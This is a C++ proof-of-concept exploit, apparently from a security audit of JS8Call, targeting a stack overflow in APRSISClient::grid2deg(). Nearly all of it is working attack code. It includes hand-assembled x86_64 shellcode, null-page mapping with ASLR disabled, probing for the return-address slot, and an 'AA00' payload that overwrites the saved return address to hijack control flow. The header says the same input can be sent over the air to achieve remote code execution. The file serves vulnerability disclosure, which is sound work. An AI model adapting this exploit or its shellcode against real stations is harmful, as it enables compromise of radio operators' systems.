/**
 * poc_vul03_rce.cpp — VUL-03 Code-Execution Proof of Concept
 *
 * Vulnerability: APRSISClient::grid2deg()  JS8_Main/APRSISClient.cpp:161-212
 *
 * This PoC demonstrates *actual control-flow hijack* — NOT a signal handler.
 * Execution is redirected by the overflow itself to attacker-controlled shellcode.
 *
 * ── Technique ───────────────────────────────────────────────────────────────
 *
 *  1. Compile with -no-pie: the text segment loads at a fixed address such as
 *     0x0000000000401234.  On x86_64 the upper 4 bytes of every text address
 *     are zero.  The saved return address on the stack therefore has the form:
 *
 *         [ 0x00000000 ][ 0x004012XX ]
 *           hi 4 bytes    lo 4 bytes
 *
 *  2. The overflow write primitive sets each 4-byte int slot to   x - 'A',
 *     giving values 0–23.  Using letter 'A' writes the value 0.
 *
 *  3. The payload "AA00" × N writes 0 to:
 *       valx[0, 2, 4, …, 2*(N-1)]   ← letter pairs (lats loop)
 *       valx[1, 3, 5, …, 2*(N-1)+1] ← digit  pairs (lons loop)
 *     When N = slot_idx/2 + 1 (probed at runtime):
 *       valx[slot_idx]   = 0  → zeroes low  4 bytes of saved return address
 *       valx[slot_idx+1] = 0  → zeroes high 4 bytes (already 0 for -no-pie)
 *     Combined: saved return address becomes 0x0000000000000000
 *
 *  4. Shellcode is mapped at virtual address 0 (null page) before the call.
 *     When grid2deg() executes `ret`, the CPU jumps to address 0 and the
 *     shellcode runs — main() never resumes.
 *
 *  Proof:  /tmp/JS8CALL_RCE_ACHIEVED.txt is created by the shellcode (not by
 *          any signal handler).  main() printing "[*] if RCE succeeded…"
 *          NEVER appears.
 *
 * ── Simplified function ──────────────────────────────────────────────────────
 *
 *  A C-style port of the vulnerable loop is used so that no C++ destructors
 *  run between the ret-addr overwrite and the `ret` instruction.  The real
 *  JS8Call function (APRSISClient.cpp:161-212) has the same overflow; the
 *  poc_vul03_impact.cpp PoC demonstrates the full C++ version crashing.
 *
 * ── Prerequisites ───────────────────────────────────────────────────────────
 *
 *   sudo sysctl -w vm.mmap_min_addr=0   # permit null-page mapping
 *
 * ── Build ────────────────────────────────────────────────────────────────────
 *
 *   g++ -std=c++17 -no-pie -fno-stack-protector -O0 -g \
 *       poc_vul03_rce.cpp -o poc_vul03_rce
 *
 * ── Relevance to JS8Call ─────────────────────────────────────────────────────
 *
 *  • CMakeLists.txt omits -fstack-protector and -pie (see VUL-06 in the audit).
 *  • Attack input arrives over-the-air: any station transmitting
 *      ATTACKER @APRSIS GRID <payload>
 *    with no knowledge of or targeting of the victim's callsign.
 *  • On non-hardened Linux builds and embedded targets (Raspberry Pi, etc.)
 *    this constitutes remote code execution with no user interaction.
 */

#include <cerrno>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <sys/mman.h>
#include <sys/personality.h>

// ── x86_64 shellcode ─────────────────────────────────────────────────────────
//
// Runs at virtual address 0 (null page).  Uses only raw syscalls — no libc.
// Position-independent via RIP-relative LEA.
//
// Layout (all offsets relative to byte 0 = address 0):
//
//  off  bytes  instruction
//  00   7      lea  rdi, [rip+0x3d]       ; rdi = &filename  (addr 68 = 0x44)
//  07   7      mov  rsi, 0x241            ; O_WRONLY|O_CREAT|O_TRUNC
//  0e   7      mov  rdx, 0x1a4            ; mode 0644
//  15   7      mov  rax, 2               ; SYS_open
//  1c   2      syscall
//  1e   3      mov  rdi, rax             ; fd
//  21   7      lea  rsi, [rip+0x3a]       ; rsi = &message   (addr 98 = 0x62)
//  28   7      mov  rdx, 31              ; message length
//  2f   7      mov  rax, 1               ; SYS_write
//  36   2      syscall
//  38   3      xor  rdi, rdi             ; exit code 0
//  3b   7      mov  rax, 60              ; SYS_exit
//  42   2      syscall
//  44  30      "/tmp/JS8CALL_RCE_ACHIEVED.txt\0"
//  62  31      "RCE via VUL-03 stack overflow!\n"
// ─────────────────────────────────────────────────────────────────────────────
static const unsigned char g_shellcode[] = {
    /* 00 */ 0x48, 0x8D, 0x3D, 0x3D, 0x00, 0x00, 0x00,   // lea rdi,[rip+0x3d]
    /* 07 */ 0x48, 0xC7, 0xC6, 0x41, 0x02, 0x00, 0x00,   // mov rsi,0x241
    /* 0e */ 0x48, 0xC7, 0xC2, 0xA4, 0x01, 0x00, 0x00,   // mov rdx,0x1a4
    /* 15 */ 0x48, 0xC7, 0xC0, 0x02, 0x00, 0x00, 0x00,   // mov rax,2
    /* 1c */ 0x0F, 0x05,                                   // syscall
    /* 1e */ 0x48, 0x89, 0xC7,                             // mov rdi,rax
    /* 21 */ 0x48, 0x8D, 0x35, 0x3A, 0x00, 0x00, 0x00,   // lea rsi,[rip+0x3a]
    /* 28 */ 0x48, 0xC7, 0xC2, 0x1F, 0x00, 0x00, 0x00,   // mov rdx,31
    /* 2f */ 0x48, 0xC7, 0xC0, 0x01, 0x00, 0x00, 0x00,   // mov rax,1
    /* 36 */ 0x0F, 0x05,                                   // syscall
    /* 38 */ 0x48, 0x31, 0xFF,                             // xor rdi,rdi
    /* 3b */ 0x48, 0xC7, 0xC0, 0x3C, 0x00, 0x00, 0x00,   // mov rax,60
    /* 42 */ 0x0F, 0x05,                                   // syscall
    /* 44 - filename (30 bytes) */
    '/', 't', 'm', 'p', '/', 'J', 'S', '8', 'C', 'A', 'L', 'L', '_',
    'R', 'C', 'E', '_', 'A', 'C', 'H', 'I', 'E', 'V', 'E', 'D', '.',
    't', 'x', 't', 0x00,
    /* 62 - message (31 bytes) */
    'R', 'C', 'E', ' ', 'v', 'i', 'a', ' ', 'V', 'U', 'L', '-', '0', '3',
    ' ', 's', 't', 'a', 'c', 'k', ' ', 'o', 'v', 'e', 'r', 'f', 'l', 'o',
    'w', '!', '\n'
};

static_assert(sizeof(g_shellcode) == 129, "shellcode layout changed — fix RIP offsets");
static_assert(sizeof(g_shellcode) <= 4096, "shellcode exceeds one page");

// ── Vulnerable function ───────────────────────────────────────────────────────
//
// C-style port of APRSISClient.cpp:161-212.  Uses the same fixed-size arrays
// and the same unguarded index arithmetic; no C++ objects so destructors
// cannot interfere with reaching the `ret` instruction.
//
// probe_slot_out != nullptr  →  probe mode: measure ret-addr slot, then return.
// probe_slot_out == nullptr  →  exploit mode: process grid normally (overflow).
// ─────────────────────────────────────────────────────────────────────────────
__attribute__((noinline, optimize("O0")))
static void grid2deg(const char *grid, size_t len, int *probe_slot_out) {
    int valx[22];   // FIXED SIZE — no bounds check in loops below
    int valy[22];
    int i = 0, j = 0, tot = 0;
    float lat = -90.0f, lon = -180.0f, sc = 10.0f;

    // ── probe mode ───────────────────────────────────────────────────────────
    if (probe_slot_out) {
        // On x86_64 the return address lives at frame-pointer + 8.
        uintptr_t fp      = (uintptr_t)__builtin_frame_address(0);
        uintptr_t ra_loc  = fp + 8;
        uintptr_t vx0_loc = (uintptr_t)&valx[0];
        *probe_slot_out   = (int)((ra_loc - vx0_loc) / sizeof(int));
        return;
    }

    // ── lats loop: letter pairs ───────────────────────────────────────────────
    // Mirrors: foreach (matched, lats) { valx[i*2]=x-A; valy[i*2]=y-A; i++; }
    for (size_t p = 0; p + 1 < len; p += 4) {
        char x = grid[p], y = grid[p + 1];
        if (x >= 'A' && x <= 'X' && y >= 'A' && y <= 'X') {
            valx[i * 2] = x - 'A';   // OOB WRITE when i >= 11
            valy[i * 2] = y - 'A';
            i++; tot++;
        }
    }

    // ── lons loop: digit pairs ────────────────────────────────────────────────
    // Mirrors: foreach (matched, lons) { valx[i*2+1]=x; valy[i*2+1]=y; i++; }
    for (size_t p = 2; p + 1 < len; p += 4) {
        char x = grid[p], y = grid[p + 1];
        if (x >= '0' && x <= '9' && y >= '0' && y <= '9') {
            valx[j * 2 + 1] = x - '0';   // OOB WRITE when j >= 11
            valy[j * 2 + 1] = y - '0';
            j++;
        }
    }

    // Accumulate (same as real JS8Call)
    for (int k = 0; k < tot; k++) {
        lon += sc * (float)valx[k];
        lat += sc * (float)valy[k];
        sc /= 10.0f;
    }
    (void)lat; (void)lon;
    // `ret` here — if saved return address was overwritten with 0,
    // CPU jumps to address 0 and executes the shellcode planted there.
}

// ── main ──────────────────────────────────────────────────────────────────────
int main(void) {
    printf("=== VUL-03 RCE Proof of Concept ===\n");
    printf("    APRSISClient::grid2deg()  JS8_Main/APRSISClient.cpp:161-212\n\n");

    // Disable ASLR for this process.  With -no-pie the text segment is already
    // at a fixed load address, but ADDR_NO_RANDOMIZE also freezes the stack
    // base and makes the probe reliable across calls.
    if (personality(ADDR_NO_RANDOMIZE) == -1) {
        perror("[-] personality(ADDR_NO_RANDOMIZE)");
        return 1;
    }

    // ── step 1: check mmap_min_addr ──────────────────────────────────────────
    {
        FILE *f = fopen("/proc/sys/vm/mmap_min_addr", "r");
        unsigned long minaddr = 65536;
        if (f) { fscanf(f, "%lu", &minaddr); fclose(f); }
        if (minaddr != 0) {
            fprintf(stderr,
                "[-] vm.mmap_min_addr = %lu  (must be 0 for null-page mapping)\n"
                "    Run:  sudo sysctl -w vm.mmap_min_addr=0\n", minaddr);
            return 1;
        }
    }

    // ── step 2: map null page RWX and plant shellcode ────────────────────────
    void *nullpage = mmap(
        (void *)0UL, 4096,
        PROT_READ | PROT_WRITE | PROT_EXEC,
        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED,
        -1, 0
    );
    if (nullpage == MAP_FAILED) {
        fprintf(stderr, "[-] mmap(0) failed: %s\n"
                        "    Run:  sudo sysctl -w vm.mmap_min_addr=0\n",
                strerror(errno));
        return 1;
    }
    if (nullpage != (void *)0UL) {
        fprintf(stderr, "[-] mmap returned %p, expected 0x0\n", nullpage);
        return 1;
    }
    memcpy(nullpage, g_shellcode, sizeof(g_shellcode));
    mprotect(nullpage, 4096, PROT_READ | PROT_EXEC);

    printf("[+] Shellcode planted at virtual address 0x0000 (%zu bytes)\n",
           sizeof(g_shellcode));
    printf("    open(\"/tmp/JS8CALL_RCE_ACHIEVED.txt\") + write + exit(0)\n\n");

    // ── step 3: probe return-address slot ────────────────────────────────────
    int slot_idx = 0;
    grid2deg("AA", 2, &slot_idx);

    // The return address spans two 4-byte int slots.
    // For non-PIE x86_64 the high slot is already zero; we only NEED to zero
    // the low slot.  Ensure we target an even slot (lats loop targets even
    // indices: valx[0], valx[2], …).
    if (slot_idx % 2 != 0) slot_idx--;   // align to even

    printf("[*] Probed stack layout:\n");
    printf("    &valx[0]       = dynamic (ASLR on stack)\n");
    printf("    return address = &valx[0] + %d bytes  (int-slot %d)\n",
           slot_idx * (int)sizeof(int), slot_idx);

    // ── step 4: build payload ─────────────────────────────────────────────────
    //
    // "AA00" × N:
    //   letter pairs → lats loop runs N times → valx[0,2,…,2*(N-1)] = 0
    //   digit  pairs → lons loop runs N times → valx[1,3,…,2*(N-1)+1] = 0
    //
    // N = slot_idx/2 + 1 ensures the last letter write hits valx[slot_idx]
    // and the last digit write hits valx[slot_idx+1] (high bytes of ret addr).
    int N = slot_idx / 2 + 1;
    std::string payload(static_cast<size_t>(N) * 4, 'A');
    for (int k = 0; k < N; k++) {
        payload[k * 4 + 2] = '0';
        payload[k * 4 + 3] = '0';
    }

    printf("[*] Payload: \"AA00\" × %d = %zu chars\n", N, payload.size());
    printf("    lats loop: %d iterations → last write: valx[%d] = 0 "
           "(low  4B of ret addr)\n", N, slot_idx);
    printf("    lons loop: %d iterations → last write: valx[%d] = 0 "
           "(high 4B of ret addr)\n", N, slot_idx + 1);
    printf("    Saved return address after overflow: 0x0000000000000000\n\n");

    // ── step 5: trigger overflow ──────────────────────────────────────────────
    printf("[*] Triggering overflow — calling grid2deg() with %zu-char payload…\n",
           payload.size());
    printf("[*] If RCE succeeds:\n");
    printf("      • grid2deg() executes `ret` → jumps to address 0x0\n");
    printf("      • Shellcode runs → writes /tmp/JS8CALL_RCE_ACHIEVED.txt\n");
    printf("      • Shellcode calls exit(0) — the lines below are NEVER printed\n\n");
    fflush(stdout);

    grid2deg(payload.c_str(), payload.size(), nullptr);   // ← OVERFLOW HERE

    // ── only reached if the overflow did NOT redirect execution ───────────────
    printf("[-] grid2deg() returned normally.\n");
    printf("    The overflow did not reach the return address with this build.\n");
    printf("    Try: objdump -d poc_vul03_rce | grep '<grid2deg' to inspect frame.\n");
    return 1;
}
